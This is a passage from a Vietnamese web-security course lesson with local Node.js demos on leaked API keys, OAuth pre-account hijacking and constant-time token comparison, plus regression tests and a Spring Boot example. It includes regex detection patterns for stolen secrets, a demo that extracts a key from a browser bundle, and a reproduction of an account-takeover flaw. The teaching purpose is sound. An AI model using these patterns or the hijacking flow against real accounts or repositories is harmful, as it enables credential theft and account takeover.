  <li><strong>Làm lộ bí mật qua Git hoặc biến <code>NEXT_PUBLIC_*</code>:</strong> commit <code>.env</code> “tạm để cả nhóm kéo về chạy cho lẹ”, hoặc đặt API key trả phí vào biến môi trường phía trình duyệt để React gọi thẳng cho đỡ phải viết thêm một tuyến backend.</li>
  <li><strong>Coi kiểm tra ở frontend là hàng rào bảo mật:</strong> chỉ kiểm độ mạnh mật khẩu trên form React/di động, ẩn nút Admin bằng CSS, hoặc nhận thẳng <code>role</code>, <code>userId</code> hay <code>totalPrice</code> từ <code>req.body</code> mà không kiểm lại trên server.</li>
  <li><strong>“Cài chạy được rồi bỏ đó không bao giờ ngó lại thư viện”:</strong> cài hàng chục gói npm hoặc Maven theo hướng dẫn rời rạc, không bao giờ chạy <code>npm audit</code>, để nguyên các gói mang CVE nghiêm trọng (đúng gốc rễ của Equifax và Log4Shell).</li>
  <li><strong>So sánh bí mật bằng <code>===</code> hoặc in thẳng dữ liệu nhạy cảm ra log:</strong> viết <code>console.log('Login request:', req.body)</code> (ghi nguyên mật khẩu dạng chữ rõ và token vào file log mãi mãi) hoặc so chữ ký webhook/token nội bộ bằng <code>===</code>.</li>
  <li><strong>Chép bừa “mẹo sửa lỗi nhanh” thiếu an toàn cho hết báo đỏ:</strong> dán <code>cors({ origin: '*', credentials: true })</code> (trình duyệt chặn nên dev lại “chữa cháy” bằng cách phản chiếu mọi <code>Origin</code> — xem Chương 5), chạy container Docker bằng quyền <code>root</code>, hoặc tắt kiểm tra chứng chỉ TLS bằng <code>NODE_TLS_REJECT_UNAUTHORIZED=0</code>.</li>
  <li><strong>Học bảo mật kiểu cưỡi ngựa xem hoa:</strong> chỉ xem video hoặc đọc thuộc lòng tên lỗ hổng OWASP mà không tự tay dựng app thử, không tự gõ đoạn vá và không chạy bài test chứng minh lỗ hổng đã đóng.</li>
</ol>

<p>Nguy hiểm không kém việc quên bảo mật là <strong>vá nửa vời</strong> — nhìn bề ngoài tưởng đã an toàn nhưng khe hở vẫn còn nguyên. Hãy giữ bảng đối chiếu dưới đây cạnh mình mỗi khi review code:</p>
<table>
  <thead>
    <tr><th>Tình huống</th><th>Cách làm TƯỞNG ĐỦ (CHƯA ĐỦ)</th><th>Cách làm KỸ THUẬT ĐÚNG</th></tr>
  </thead>
  <tbody>
    <tr><td>Lỡ đẩy <code>.env</code> lên GitHub</td><td>Chạy <code>git rm .env</code> rồi push thêm commit mới</td><td><strong>Thu hồi và xoay mọi khoá bị lộ ngay lập tức</strong>, thêm <code>.env</code> vào <code>.gitignore</code>, dọn lịch sử Git, bật quét bí mật</td></tr>
    <tr><td>Gọi API trả phí bên thứ ba từ Next.js</td><td>Đặt khoá vào <code>NEXT_PUBLIC_*</code> và nghĩ mã đã nén (minify) là giấu được (hoặc mở proxy công khai không giới hạn tần suất)</td><td>Đi qua tuyến proxy backend của mình (<code>/api/v1/...</code>) với khoá trong biến môi trường server, <strong>kèm rate limit (ví dụ <code>express-rate-limit</code>), yêu cầu đăng nhập nếu có thể, giới hạn tham số truy vấn và đặt hạn mức chi tiêu/cảnh báo ở nhà cung cấp</strong>; thu hồi &amp; xoay mọi khoá từng bị lộ</td></tr>
    <tr><td>So sánh API key nội bộ hoặc chữ ký HMAC webhook</td><td><code>if (req.headers['x-token'] === SECRET)</code></td><td>Đổi cả hai sang <code>Buffer</code> UTF-8, kiểm độ dài byte trước, rồi dùng <code>crypto.timingSafeEqual(a, b)</code> (Java dùng <code>MessageDigest.isEqual</code>) — dùng token có độ dài cố định hoặc băm SHA-256 / HMAC cả hai trước khi so để không rò độ dài</td></tr>
    <tr><td>Gộp đăng nhập Google OAuth vào email đã có</td><td>Đặt <code>emailVerified = true</code> và giữ nguyên <code>passwordHash</code> cũ</td><td>Chỉ gộp theo email <strong>khi nhà cung cấp OAuth khẳng định <code>email_verified: true</code></strong>; nếu tài khoản nội bộ chưa xác thực, đặt <code>passwordHash = null</code> trước khi bật <code>emailVerified = true</code>, và <strong>huỷ mọi phiên/token đang có</strong> của tài khoản cũ khi gộp</td></tr>
    <tr><td>Kiểm dữ liệu form (mật khẩu, vai trò, giá tiền)</td><td>Chỉ kiểm ở React / app di động và ẩn ô không muốn người dùng sửa</td><td>Kiểm dữ liệu và phân quyền dứt khoát ở <strong>máy chủ</strong>; dùng chung hoặc đồng bộ luật đó ra UI để trải nghiệm tốt</td></tr>
    <tr><td>Quản lý gói phụ thuộc npm / Maven</td><td>Commit code chạy được mà bỏ qua lockfile và cảnh báo bảo mật</td><td>Commit lockfile (<code>package-lock.json</code>), chạy <code>npm audit</code> / Dependabot, rà cả gói phụ thuộc bắc cầu</td></tr>
  </tbody>
</table>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — “Web này chỉ là đồ án sinh viên chạy trên VPS nhỏ, chẳng ai biết địa chỉ IP hay đường dẫn admin đâu nên làm xong bảo vệ rồi hẵng lo bảo mật.”</strong> Kẻ tấn công không ngồi chọn nạn nhân bằng tay: các máy quét tự động rà toàn bộ dải địa chỉ IPv4 công khai suốt ngày đêm, gõ cửa mọi cổng mở và thử sẵn các đường dẫn như <code>/.env</code>, <code>/.git/config</code>, <code>/admin</code> chỉ vài giờ sau khi một máy chủ mới lên mạng. Trên GitHub, bot quét mọi lượt push công khai bất kể kho của bạn có 0 sao hay 10.000 sao. Thói quen bảo mật bạn bỏ qua ở đồ án sinh viên sẽ trở thành đúng những lỗi bạn mang vào kỳ thực tập OJT.</p></div>

<h3>Chạy thử từng bước: thấy tận mắt lộ khoá, lỗi gộp OAuth, và khoá chặt bằng test</h3>
<p>Hãy biến đúng những sự cố thật ở trên thành chương trình bạn tự chạy và nhìn tận mắt ngay bây giờ. Nhắc lại <strong>luật đạo đức từ Bài 0.8</strong>: mọi kịch bản bên dưới chạy <strong>100% cục bộ trong Node.js trên máy của chính bạn</strong> (gọi yêu cầu giả lập tới <code>127.0.0.1</code> trên dữ liệu trong bộ nhớ) — tuyệt đối không chạy trình quét bí mật, kịch bản dò mật khẩu hay thử nghiệm khai thác vào bất kỳ kho mã, máy chủ hay tên miền nào bạn không sở hữu hoặc không có văn bản cho phép.</p>
<p>Cả ba tệp dưới đây chạy thẳng trên <strong>Node.js 22+</strong> (Mac, Windows hoặc Linux), <strong>không cần cài bất kỳ gói ngoài nào</strong> và <strong>không cần cờ thử nghiệm</strong> (chỉ dùng chuẩn Web <code>Request</code>/<code>Response</code>, <code>node:crypto</code> và <code>node:test</code> có sẵn trong Node).</p>

<h4>Bước 1 — Nhìn cách bot bắt khoá lộ và cách proxy backend giấu khoá hoàn toàn</h4>
<p>Lưu tệp sau thành <code>01-lo-khoa-va-proxy.mjs</code> và chạy <code>node 01-lo-khoa-va-proxy.mjs</code>. Phần A mô phỏng một bot quét tự động đọc đoạn diff Git bị lọt bí mật bằng ba biểu thức chính quy (regex) cơ bản (nhận diện chuỗi kết nối PostgreSQL chứa <code>user:password@</code>, dòng gán <code>NEXT_PUBLIC_*KEY=</code> và tiền tố khoá thanh toán dạng Stripe như <code>sk_test_…</code> hoặc <code>sk_live_…</code>); Phần B so sánh một gói JS gửi xuống trình duyệt chưa an toàn (nhúng cứng khoá kiểu <code>NEXT_PUBLIC_*</code>) với một tuyến proxy backend an toàn:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 1: Lộ khoá API trong diff Git &amp; gói JS trình duyệt so với proxy backend an toàn.</span>
<span class="tok-comment">// Dùng chuẩn Web Request/Response có sẵn trong Node 22+ (cùng mô hình với Next.js Route Handlers).</span>

<span class="tok-comment">// Bí mật phía server lúc chạy (ngoài thực tế đọc từ process.env.GIF_API_KEY)</span>
const SERVER_GIF_API_KEY = 'DEMO_GIPHY_LIVE_KEY_9f8a7b6c5d4e3f2a';

<span class="tok-comment">// Kho GIF giả lập cục bộ (không gọi ra Internet)</span>
const fakeUpstreamCatalog = [
  { id: 'gif-1', tag: 'cat', title: 'Coding Cat Typing Fast' },
  { id: 'gif-2', tag: 'bug', title: 'Fixing Bug At 2AM' },
];

<span class="tok-comment">// --- PHẦN A: Mô phỏng bot quét tự động soi diff của một commit Git công khai ---</span>
const leakedCommitDiff = [
  'diff --git a/.env b/.env',
  '+DATABASE_URL=postgres://app:SuperSecret2026@db.internal:5432/labflow',
  '+NEXT_PUBLIC_GIPHY_API_KEY=' + SERVER_GIF_API_KEY,
  '+STRIPE_SECRET_KEY=sk_test_demo_000000000000000000000000',
].join('&#92;n');

const secretPatterns = [
  { name: 'Postgres URI with password', regex: /postgres:&#92;/&#92;/[^:&#92;s]+:[^@&#92;s]+@/ },
  { name: 'Publicly prefixed API key', regex: /NEXT_PUBLIC_[A-Z0-9_]*KEY=[A-Za-z0-9_-]{12,}/ },
  { name: 'Payment secret key prefix', regex: /sk_(live|test)_[A-Za-z0-9_]{16,}/ },
];

console.log('=== PART A: How bots spot leaked keys in a public commit (in milliseconds) ===');
for (const line of leakedCommitDiff.split('&#92;n')) {
  for (const rule of secretPatterns) {
    if (rule.regex.test(line)) {
      <span class="tok-comment">// Cố ý cắt 48 ký tự đầu trong demo rút gọn này để không in toàn bộ khoá bí mật</span>
      console.log('[ALERT] ' + rule.name + ' matched -&gt; ' + line.slice(0, 48) + '...');
    }
  }
}

<span class="tok-comment">// --- PHẦN B: Bộ xử lý tuyến so sánh gói JS lỗi với proxy backend an toàn ---</span>
function handleRequest(req) {
  const url = new URL(req.url);

  <span class="tok-comment">// CHƯA AN TOÀN: nhúng thẳng khoá vào mã JS trình duyệt (như NEXT_PUBLIC_* lúc build)</span>
  if (url.pathname === '/unsafe/app.bundle.js') {
    return new Response(
      'const GIF_KEY = "' + SERVER_GIF_API_KEY + '"; fetch("https://api.example/gifs?key=" + GIF_KEY);',
      { status: 200, headers: { 'Content-Type': 'application/javascript' } },
    );
  }

  <span class="tok-comment">// AN TOÀN: gói JS trình duyệt CHỈ gọi tuyến backend của mình, không có bí mật nào</span>
  if (url.pathname === '/safe/app.bundle.js') {
    return new Response('fetch("/api/v1/gifs?q=cat").then((r) =&gt; r.json());', {
      status: 200,
      headers: { 'Content-Type': 'application/javascript' },
    });
  }

  <span class="tok-comment">// AN TOÀN: proxy backend giữ khoá trên server và chỉ trả kết quả đã lọc</span>
  <span class="tok-comment">// (Ngoài thực tế cần thêm rate limit, xác thực nếu được, kiểm tham số q và cache ở server bằng Map/Redis)</span>
  if (url.pathname === '/api/v1/gifs') {
    const q = (url.searchParams.get('q') || '').trim().toLowerCase();
    <span class="tok-comment">// Server tự dùng SERVER_GIF_API_KEY ở hậu trường khi gọi dịch vụ ngoài; không gửi xuống client</span>
    const items = fakeUpstreamCatalog.filter((item) =&gt; item.tag.includes(q));
    return Response.json(
      { query: q, count: items.length, items },
      <span class="tok-comment">// Cache-Control: public cho phép trình duyệt/CDN dùng lại phản hồi không riêng tư trong 60 giây</span>
      { status: 200, headers: { 'Cache-Control': 'public, max-age=60' } },
    );
  }

  return Response.json({ error: 'NOT_FOUND' }, { status: 404 });
}

console.log('&#92;n=== PART B: Browser view — unsafe bundle vs. safe backend proxy ===');

<span class="tok-comment">// 1. Bất kỳ ai mở DevTools / curl gói JS lỗi đều đọc ra khoá gốc</span>
const unsafeJs = await handleRequest(new Request('http://127.0.0.1/unsafe/app.bundle.js')).text();
const extracted = unsafeJs.match(/DEMO_GIPHY_[A-Za-z0-9_]+/);
console.log('Unsafe bundle contains key? -&gt;', Boolean(extracted), '| stolen:', extracted ? extracted[0] : 'none');

<span class="tok-comment">// 2. Gói JS an toàn không chứa khoá; trình duyệt gọi qua proxy backend</span>
const safeJs = await handleRequest(new Request('http://127.0.0.1/safe/app.bundle.js')).text();
console.log('Safe bundle contains key?   -&gt;', safeJs.includes(SERVER_GIF_API_KEY));

const proxyRes = handleRequest(new Request('http://127.0.0.1/api/v1/gifs?q=cat'));
const proxyBody = await proxyRes.json();
console.log('Backend proxy HTTP status   -&gt;', proxyRes.status, '| Cache-Control:', proxyRes.headers.get('cache-control'));
console.log('Backend proxy JSON response -&gt;', JSON.stringify(proxyBody));
console.log('Key leaked in JSON body?    -&gt;', JSON.stringify(proxyBody).includes(SERVER_GIF_API_KEY));</code></pre>
<div class="out">=== PART A: How bots spot leaked keys in a public commit (in milliseconds) ===
[ALERT] Postgres URI with password matched -&gt; +DATABASE_URL=postgres://app:SuperSecret2026@db....
[ALERT] Publicly prefixed API key matched -&gt; +NEXT_PUBLIC_GIPHY_API_KEY=DEMO_GIPHY_LIVE_KEY_9...
[ALERT] Payment secret key prefix matched -&gt; +STRIPE_SECRET_KEY=sk_test_demo_0000000000000000...

=== PART B: Browser view — unsafe bundle vs. safe backend proxy ===
Unsafe bundle contains key? -&gt; true | stolen: DEMO_GIPHY_LIVE_KEY_9f8a7b6c5d4e3f2a
Safe bundle contains key?   -&gt; false
Backend proxy HTTP status   -&gt; 200 | Cache-Control: public, max-age=60
Backend proxy JSON response -&gt; {"query":"cat","count":1,"items":[{"id":"gif-1","tag":"cat","title":"Coding Cat Typing Fast"}]}
Key leaked in JSON body?    -&gt; false</div>
<p>Đặt Phần A và Phần B cạnh nhau, bạn thấy ngay bản chất: chưa tới mười dòng biểu thức chính quy đã bắt gọn ba bí mật bị lọt trong nháy mắt, và chỉ một dòng mã đã trích được khoá gốc ra khỏi <code>/unsafe/app.bundle.js</code>. Lưu ý rằng Phần A chỉ là mô phỏng rút gọn và cố ý cắt dòng 48 ký tự đầu để không in cả khoá bí mật — bot thật dùng hàng trăm mẫu cộng đo độ ngẫu nhiên (entropy), và tự động gọi xác thực thử khoá lên nhà cung cấp. Ở phía proxy, đưa khoá về sau tuyến <code>/api/v1/gifs</code> giúp khoá không xuống trình duyệt, nhưng <strong>một proxy mở cho mọi người mà không giới hạn tần suất không đủ chặn đốt hạn mức</strong> (kẻ xấu chỉ chuyển từ "chép khoá" sang "gọi proxy hàng loạt"): ngoài thực tế, proxy phải đi kèm rate limit (ví dụ <code>express-rate-limit</code>), yêu cầu đăng nhập nếu có thể, giới hạn chặt tham số <code>q</code> và đặt hạn mức chi tiêu/cảnh báo ở phía nhà cung cấp. Ngoài ra, hãy hiểu đúng header <code>Cache-Control: public, max-age=60</code>: header này chỉ cho phép trình duyệt/CDN dùng lại phản hồi trong 60 giây; muốn thật sự giảm số lần gọi API bên thứ ba giữa nhiều người dùng thì cần thêm bộ nhớ đệm ở server (như <code>Map</code> có TTL hoặc Redis) — và cảnh báo rằng <code>public</code> chỉ dùng cho dữ liệu không riêng tư.</p>

<h4>Bước 2 — Tái hiện lỗi gộp tài khoản OAuth và so sánh token theo thời gian hằng</h4>
<p>Lưu tệp sau thành <code>02-so-bi-mat-va-oauth.mjs</code> và chạy <code>node 02-so-bi-mat-va-oauth.mjs</code>. Kịch bản này tái hiện cả hai nửa của Sự cố thật số 2 từ sổ lỗi dự án sinh viên: trước hết nhìn mật khẩu kẻ xấu đăng ký trước bỗng đăng nhập được sau khi chủ thật đăng nhập Google, rồi vá sạch; sau đó so sánh token nội bộ an toàn bằng <code>crypto.timingSafeEqual</code>:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 2: Hai lỗi backend tinh vi ngoài đời — gộp OAuth chiếm tài khoản &amp; so sánh token thiếu an toàn.</span>
<span class="tok-comment">// Chỉ dùng module node:crypto có sẵn trong Node (không cần npm install).</span>

import crypto from 'node:crypto';

<span class="tok-comment">// --- PHẦN A: Chiếm tài khoản từ trước qua gộp OAuth (Pre-account hijacking) ---</span>
function createInitialUsers() {
  <span class="tok-comment">// Kẻ xấu đăng ký TRƯỚC bằng email của nạn nhân trước khi chủ thật tạo tài khoản.</span>
  <span class="tok-comment">// Tài khoản chưa xác thực email nên lúc này đăng nhập mật khẩu bị chặn.</span>
  return new Map([
    [
      'lan@fpt.edu.vn',
      {
        email: 'lan@fpt.edu.vn',
        <span class="tok-comment">// Giá trị mô phỏng; thực tế lưu chuỗi băm thật từ bcrypt/argon2 (Chương 4.1)</span>
        passwordHash: 'hash_of_attacker_password',
        emailVerified: false,
        oauthProviders: [],
      },
    ],
  ]);
}

function loginWithPassword(users, email, passwordHash) {
  const user = users.get(email);
  if (!user) return { ok: false, reason: 'USER_NOT_FOUND' };
  if (!user.emailVerified) return { ok: false, reason: 'EMAIL_NOT_VERIFIED' };
  if (!user.passwordHash) return { ok: false, reason: 'PASSWORD_LOGIN_DISABLED' };
  <span class="tok-comment">// Mô phỏng; thực tế dùng bcrypt/argon2 verify ở Chương 4.1, không tự so chuỗi băm bằng !==</span>
  if (user.passwordHash !== passwordHash) return { ok: false, reason: 'WRONG_PASSWORD' };
  return { ok: true, reason: 'LOGGED_IN' };
}

<span class="tok-comment">// CHƯA AN TOÀN: bật emailVerified = true khi đăng nhập OAuth nhưng GIỮ NGUYÊN mật khẩu cũ chưa xác thực</span>
function mergeOAuthUnsafe(users, email, provider) {
  const user = users.get(email);
  user.emailVerified = true;
  user.oauthProviders.push(provider);
}

<span class="tok-comment">// AN TOÀN: chỉ gộp khi nhà cung cấp OAuth khẳng định email_verified === true;</span>
<span class="tok-comment">// xoá mật khẩu cũ chưa xác thực VÀ huỷ mọi phiên/token đang có của tài khoản cũ</span>
function mergeOAuthSafe(users, email, provider) {
  const user = users.get(email);
  if (!user.emailVerified) {
    user.passwordHash = null;
  }
  user.emailVerified = true;
  user.oauthProviders.push(provider);
}

console.log('=== PART A: OAuth pre-account hijacking ===');
const unsafeDb = createInitialUsers();
console.log('1. Before victim uses Google, attacker tries password -&gt;', JSON.stringify(loginWithPassword(unsafeDb, 'lan@fpt.edu.vn', 'hash_of_attacker_password')));
mergeOAuthUnsafe(unsafeDb, 'lan@fpt.edu.vn', 'google');
console.log('2. [UNSAFE] After victim signs in with Google, attacker tries password -&gt;', JSON.stringify(loginWithPassword(unsafeDb, 'lan@fpt.edu.vn', 'hash_of_attacker_password')));

const safeDb = createInitialUsers();
mergeOAuthSafe(safeDb, 'lan@fpt.edu.vn', 'google');
console.log('3. [SAFE]   After victim signs in with Google, attacker tries password -&gt;', JSON.stringify(loginWithPassword(safeDb, 'lan@fpt.edu.vn', 'hash_of_attacker_password')));

<span class="tok-comment">// --- PHẦN B: So sánh bí mật theo thời gian hằng (tránh rò thời gian của ===) ---</span>
export function safeTokenEqual(provided, expected) {
  if (typeof provided !== 'string' || typeof expected !== 'string') return false;
  const a = Buffer.from(provided, 'utf8');
  const b = Buffer.from(expected, 'utf8');
  <span class="tok-comment">// Thời gian hằng khi hai chuỗi cùng độ dài byte; trả false sớm có thể rò độ dài,</span>
  <span class="tok-comment">// nên dùng token độ dài cố định hoặc băm SHA-256 / HMAC cả hai trước khi so</span>
  if (a.length !== b.length) return false;
  return crypto.timingSafeEqual(a, b);
}

const INTERNAL_TOKEN = 'int_tok_84f9e2c1a7b3d605';
console.log('&#92;n=== PART B: Constant-time comparison with crypto.timingSafeEqual ===');
console.log('Exact token match     -&gt;', safeTokenEqual('int_tok_84f9e2c1a7b3d605', INTERNAL_TOKEN));
console.log('Wrong last character  -&gt;', safeTokenEqual('int_tok_84f9e2c1a7b3d609', INTERNAL_TOKEN));
console.log('Different byte length -&gt;', safeTokenEqual('short', INTERNAL_TOKEN));</code></pre>
<div class="out">=== PART A: OAuth pre-account hijacking ===
1. Before victim uses Google, attacker tries password -&gt; {"ok":false,"reason":"EMAIL_NOT_VERIFIED"}
2. [UNSAFE] After victim signs in with Google, attacker tries password -&gt; {"ok":true,"reason":"LOGGED_IN"}
3. [SAFE]   After victim signs in with Google, attacker tries password -&gt; {"ok":false,"reason":"PASSWORD_LOGIN_DISABLED"}

=== PART B: Constant-time comparison with crypto.timingSafeEqual ===
Exact token match     -&gt; true
Wrong last character  -&gt; false
Different byte length -&gt; false</div>
<p>Ngoài thực tế, đặt <code>passwordHash = null</code> cho tài khoản nội bộ chưa xác thực mới chỉ là một phần của việc gộp tài khoản OAuth an toàn — luôn buộc thêm hai chốt sau:</p>
<ul>
  <li><strong>Chỉ gộp theo email khi nhà cung cấp OAuth khẳng định <code>email_verified: true</code>:</strong> không bao giờ tin một địa chỉ email chưa được xác thực từ nhà cung cấp OAuth (đồng thời vẫn phân biệt tài khoản nội bộ đã hay chưa xác thực).</li>
  <li><strong>Huỷ mọi phiên và token đang có của tài khoản cũ khi gộp:</strong> vô hiệu hoá toàn bộ session, refresh token và token đặt lại mật khẩu gắn với tài khoản tồn tại trước đó để kẻ lập trước không còn giữ được phiên hợp lệ nào.</li>
</ul>
<div class="callout ok"><strong>Giải thích cú pháp nhanh — vì sao dùng <code>Buffer.from(...)</code> và <code>crypto.timingSafeEqual(a, b)</code>?</strong>
<p>Phép so sánh <code>===</code> bình thường trong JavaScript duyệt từng ký tự từ trái sang phải và <em>dừng ngay lập tức</em> ở byte đầu tiên không khớp. Qua hàng nghìn yêu cầu đo độ trễ cực mịn, kẻ tấn công có thể khai thác chênh lệch thời gian (gọi là <strong>timing side-channel — kênh kề thời gian</strong>) để đoán dần từng ký tự của token bí mật. <code>Buffer.from(str, 'utf8')</code> đổi chuỗi thành mảng byte UTF-8 thô, còn <code>crypto.timingSafeEqual(a, b)</code> so sánh trong <strong>thời gian hằng khi hai <code>Buffer</code> cùng độ dài byte</strong>. Vì <code>timingSafeEqual</code> ném lỗi <code>RangeError</code> nếu khác độ dài, bạn bắt buộc kiểm <code>if (a.length !== b.length) return false;</code> trước — và vì trả <code>false</code> sớm có thể làm lộ độ dài bí mật, token nên có độ dài cố định, hoặc băm SHA-256 / HMAC cả hai trước khi so để độ dài luôn bằng nhau.</p></div>

<h4>Bước 3 — Khoá chặt cả ba lớp phòng thủ bằng bộ test tự động</h4>
<p>Lưu tệp sau thành <code>03-kiem-tra-loi-sinh-vien.mjs</code> và chạy <code>node --test --test-reporter=spec 03-kiem-tra-loi-sinh-vien.mjs</code>. Giống như ở Bài 0.8, một bản vá bảo mật chỉ thật sự xong khi có bài test tự động chặn không cho lỗi quay lại ở các commit sau:</p>
<pre><code class="language-javascript"><span class="tok-comment">// Demo 3: Bộ test hồi quy bảo mật tự động khoá chặt cả ba cách vá.</span>
<span class="tok-comment">// Chạy bằng lệnh: node --test --test-reporter=spec 03-kiem-tra-loi-sinh-vien.mjs</span>

import test from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';

function safeTokenEqual(provided, expected) {
  if (typeof provided !== 'string' || typeof expected !== 'string') return false;
  const a = Buffer.from(provided, 'utf8');
  const b = Buffer.from(expected, 'utf8');
  if (a.length !== b.length) return false;
  return crypto.timingSafeEqual(a, b);
}

function mergeOAuthSafe(user, provider) {
  if (!user.emailVerified) {
    user.passwordHash = null;
  }
  user.emailVerified = true;
  user.oauthProviders.push(provider);
  return user;
}

function checkFrontendBundleHasNoSecrets(bundleCode) {
  const forbidden = [/DEMO_GIPHY_[A-Za-z0-9_]+/, /sk_(live|test)_[A-Za-z0-9_]{16,}/, /postgres:&#92;/&#92;/[^:&#92;s]+:[^@&#92;s]+@/];
  return forbidden.every((pattern) =&gt; !pattern.test(bundleCode));
}

test('frontend bundle never embeds server API keys', () =&gt; {
  const safeBundle = 'fetch("/api/v1/gifs?q=cat").then((r) =&gt; r.json());';
  const leakyBundle = 'const key = "DEMO_GIPHY_LIVE_KEY_9f8a7b6c5d4e3f2a";';
  assert.equal(checkFrontendBundleHasNoSecrets(safeBundle), true);
  assert.equal(checkFrontendBundleHasNoSecrets(leakyBundle), false);
});

test('merging OAuth into an unverified account clears the pre-registered password', () =&gt; {
  const account = {
    email: 'lan@fpt.edu.vn',
    passwordHash: 'hash_of_attacker_password',
    emailVerified: false,
    oauthProviders: [],
  };
  mergeOAuthSafe(account, 'google');
  assert.equal(account.emailVerified, true);
  assert.equal(account.passwordHash, null);
});

test('safeTokenEqual accepts exact token and safely rejects wrong or shorter tokens', () =&gt; {
  const secret = 'int_tok_84f9e2c1a7b3d605';
  assert.equal(safeTokenEqual(secret, secret), true);
  assert.equal(safeTokenEqual('int_tok_84f9e2c1a7b3d600', secret), false);
  assert.equal(safeTokenEqual('short', secret), false);
  assert.equal(safeTokenEqual(undefined, secret), false);
});</code></pre>
<div class="out">✔ frontend bundle never embeds server API keys (0.523125ms)
✔ merging OAuth into an unverified account clears the pre-registered password (0.08ms)
✔ safeTokenEqual accepts exact token and safely rejects wrong or shorter tokens (0.088458ms)
ℹ tests 3
ℹ suites 0
ℹ pass 3
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 62.705958</div>

<h4>Cách kỹ sư phát hiện những lỗi này (kiểm thủ công &amp; công cụ thật)</h4>
<ul>
  <li><strong>Tự kiểm gói frontend trên trình duyệt:</strong> mở Chrome DevTools → thẻ <em>Network</em> và <em>Sources</em>, nhấn Ctrl/Cmd+Shift+F rồi tìm tiền tố API key của bạn hoặc chữ <code>API_KEY</code>. Nếu nó hiện ra trong bất kỳ tệp <code>.js</code> nào trình duyệt tải về thì mọi khách truy cập đều đã có khoá đó.</li>
  <li><strong>Tự kiểm lịch sử Git của kho mình:</strong> chạy <code>git log --all --full-history -- .env</code> trong kho dự án của chính bạn để chắc chắn không ai từng lỡ commit <code>.env</code> ở một nhánh hay commit cũ.</li>
  <li><strong>Công cụ tự động các công ty dùng:</strong> <strong>gitleaks</strong> (quét bí mật cục bộ trước khi commit và trong CI, Chương 7), <strong>GitHub Secret Scanning &amp; Push Protection</strong> (chặn ngay lệnh <code>git push</code> nếu phát hiện chuỗi giống khoá chuẩn trước khi lên tới GitHub), <strong>npm audit</strong> và <strong>Dependabot / Renovate</strong> (báo động gói trực tiếp lẫn gói bắc cầu dính CVE, Chương 8), cùng <strong>OWASP Dependency-Check</strong> (rất phổ biến với dự án Java/Maven/Spring Boot).</li>
</ul>

<h4>Bên Spring Boot / Java thì viết thế nào?</h4>
<p>Nếu bạn cũng làm backend Java / Spring Boot (ở môn trên trường hay khi vào đội doanh nghiệp ở FPT Software), đúng hai nguyên tắc bảo vệ đó áp dụng y hệt — nạp bí mật từ biến môi trường lúc chạy qua chú thích <code>@Value</code> (tuyệt đối không viết cứng vào tệp <code>application.properties</code> đẩy lên Git) và so sánh token nội bộ bằng hàm so thời gian hằng có sẵn trong JDK là <code>MessageDigest.isEqual</code> (đoạn này chỉ minh hoạ cú pháp, không chạy trong bài; cùng hành vi với Demo 1 và Demo 2 ở trên):</p>
<pre><code class="language-java"><span class="tok-comment">// Minh hoạ Spring Boot controller (không chạy trong bài; cùng logic với Demo 1 &amp; Demo 2).</span>
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import org.springframework.beans.factory.annotation.Value;
import org.springframework.http.HttpStatus;
import org.springframework.http.ResponseEntity;
import org.springframework.web.bind.annotation.*;

@RestController
@RequestMapping("/api/v1")
public class SafeProxyController {

    <span class="tok-comment">// Đọc GIF_API_KEY từ biến môi trường lúc chạy ở server — không gửi xuống trình duyệt hay Git</span>
    @Value("&#36;{GIF_API_KEY}")
    private String gifApiKey;

    @Value("&#36;{INTERNAL_ROLE_TOKEN}")
    private String expectedInternalToken;

    @PostMapping("/internal/role")
    public ResponseEntity&lt;String&gt; updateRole(
            @RequestHeader(value = "X-Internal-Token", required = false) String providedToken) {
        if (providedToken == null) {
            return ResponseEntity.status(HttpStatus.UNAUTHORIZED).body("MISSING_TOKEN");
        }
        byte[] a = providedToken.getBytes(StandardCharsets.UTF_8);
        byte[] b = expectedInternalToken.getBytes(StandardCharsets.UTF_8);
        <span class="tok-comment">// Thời gian hằng khi cùng độ dài (trả sớm có thể rò độ dài nên dùng token độ dài cố định hoặc băm SHA-256/HMAC)</span>
        if (!MessageDigest.isEqual(a, b)) {
            return ResponseEntity.status(HttpStatus.FORBIDDEN).body("INVALID_TOKEN");
        }
        return ResponseEntity.ok("ROLE_UPDATED");
    }
}</code></pre>
<p><em>Giải thích cú pháp Java nhanh:</em> <code>@Value("&#36;{GIF_API_KEY}")</code> là annotation (chú thích) báo Spring Boot tự bơm giá trị biến môi trường <code>GIF_API_KEY</code> lúc khởi động mà không phải ghi khoá thật vào mã nguồn; còn <code>MessageDigest.isEqual(a, b)</code> là hàm chuẩn của JDK thực hiện so sánh mảng byte theo thời gian hằng <em>khi hai mảng có cùng độ dài</em> — tương đương với <code>crypto.timingSafeEqual</code> bên Node.js (vì hàm trả <code>false</code> sớm khi khác độ dài nên độ dài vẫn có thể bị lộ; hãy dùng token có độ dài cố định, hoặc băm SHA-256 / HMAC cả hai trước khi so).</p>

<h3>Cách học khoá này không lạc hướng — lộ trình 4 chặng</h3>
<p>Nhìn từ ngoài vào, bảo mật web trông rất mênh mông — SQLi, XSS, CSRF, SSRF, JWT, CSP, RBAC, bí mật Docker, chuỗi cung ứng npm, log SIEM… Sinh viên hay bị ngợp vì học rời rạc từng mẹo không theo thứ tự. Thay vào đó, hãy gom cả 11 chương thành <strong>bốn chặng nối tiếp nhau</strong>, giống như leo một cung đường có bốn trạm dừng rõ ràng:</p>
<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-0-9-bat-dau-khi-khong-co-a2.webp" alt="Minh hoạ lộ trình học bốn chặng nối tiếp nhau như con đường leo núi qua bốn trạm mốc từ bàn thực hành nhập môn lên tới pháo đài web vững chắc."></p>

<div class="lz-map">
